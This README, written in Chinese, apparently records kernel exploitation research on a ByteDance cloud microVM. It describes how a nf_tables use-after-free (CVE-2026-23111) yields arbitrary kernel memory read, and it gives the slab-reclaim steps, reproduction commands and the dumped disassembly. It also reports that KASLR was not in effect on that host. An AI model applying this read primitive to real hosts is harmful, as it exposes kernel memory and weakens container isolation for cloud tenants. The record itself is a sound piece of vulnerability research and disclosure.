# Kata MicroVM Kernel Dump

从一台豆包办公云主机（Kata Containers + KVM 微虚拟机）内存中直接 dump 内核 `.text` 的实证记录。

## 结论

- 内核：`6.6.95.bck.4-rc6-amd64`（STE-Kernel@ByteDance，2026-11-19 15:10:04 UTC 构建）
- `_text` 实际位于 `0xffffffff81000000` —— **KASLR 未生效**（尽管 `CONFIG_RANDOMIZE_BASE=y`）
- 通过 CVE-2026-23111（nf_tables catchall UAF）获得任意读原语，dump 出 `.text` 前 4096 字节
- 反汇编验证为 `startup_64` 开头，逐字节正确

## 任意读原理

1. UAF 释放 `struct nft_chain`（120 字节 → kmalloc-128）
2. 用 250 个 table 的 120 字节 userdata 占回该 slab，偏移 88（`chain->name`）写入目标内核地址
3. `GETRULE` dump 时内核对 `chain->name` 解引用，字符串回显到用户态
4. 逐 8 字节拼接，得到任意内核地址内容

## 验证：`0xffffffff81000000` 反汇编

```
fc                    cld
0f 01 15 a0 2b 26 03  lgdt   [rip+0x3262ba0]
b8 10 00 00 00        mov    eax,0x10
8e d8                 mov    ds,eax
8e c0                 mov    es,eax
8e d0                 mov    ss,eax
bf 60 1b 26 03        mov    edi,0x3261b60
89 de                 mov    esi,ebx
8b 0d 10 14 34 03     mov    ecx,[rip+0x3341410]
c1 e9 02              shr    ecx,0x2
f3 a5                 rep movs
bc d0 6b 26 03        mov    esp,0x3266bd0
0f 20 e0              mov    rax,cr4
83 c8 20              or     eax,0x20      ; PAE
0f 22 e0              mov    cr4,rax
b9 80 00 00 c0        mov    ecx,0xc0000080
0f 32                 rdmsr
0f ba e8 08           bts    eax,0x8       ; LME
0f 30                 wrmsr
b8 00 00 a1 02        mov    eax,0x2a10000
0f 22 d8              mov    cr3,rax
b8 01 00 00 80        mov    eax,0x80000001
0f 22 c0              mov    cr0,rax       ; PG
```

## 复现

```sh
cd poc
make e61                                   # 编译带扩展的版本
make dump N=16                             # 打印 _text 前 128 字节
make dump-bin N=512                        # 生成 text.bin + text.asm
make dump BASE=0xffffffff81000000 N=4      # 自定义地址与长度
```

`e61` 支持三个环境变量入口：

- `PROBE_ADDR=0x...`：读单个 8 字节
- `SCAN_BASE=0x... SCAN_N=n`：区间扫描，只打印落在内核地址范围内的值
- `DUMP_BASE=0x... DUMP_N=n`：连续 dump，逐 8 字节原样输出

## 文件

- `text_ffffffff81000000_4k.bin`：原始字节（4096 字节）
- `text_ffffffff81000000_4k.asm`：`objdump -D -b binary -m i386:x86-64 -M intel` 反汇编

## 局限

每 8 字节读取 = 删 250 + 建 250 条 netlink 消息 ≈ 100 ms。4 KB 耗时约 50 秒；全量 18 MB 推算约 60 小时，故只做定向 dump。

## 参考

- CVE-2026-23111 公开 PoC：`Knz-source/CVE-2026-23111-POC-noddlenpottato`
- 上游修复点：`net/netfilter/nf_tables_api.c` 的 `nft_map_catchall_activate()` 中 `nft_set_elem_active()` 判定缺少/多余 `!`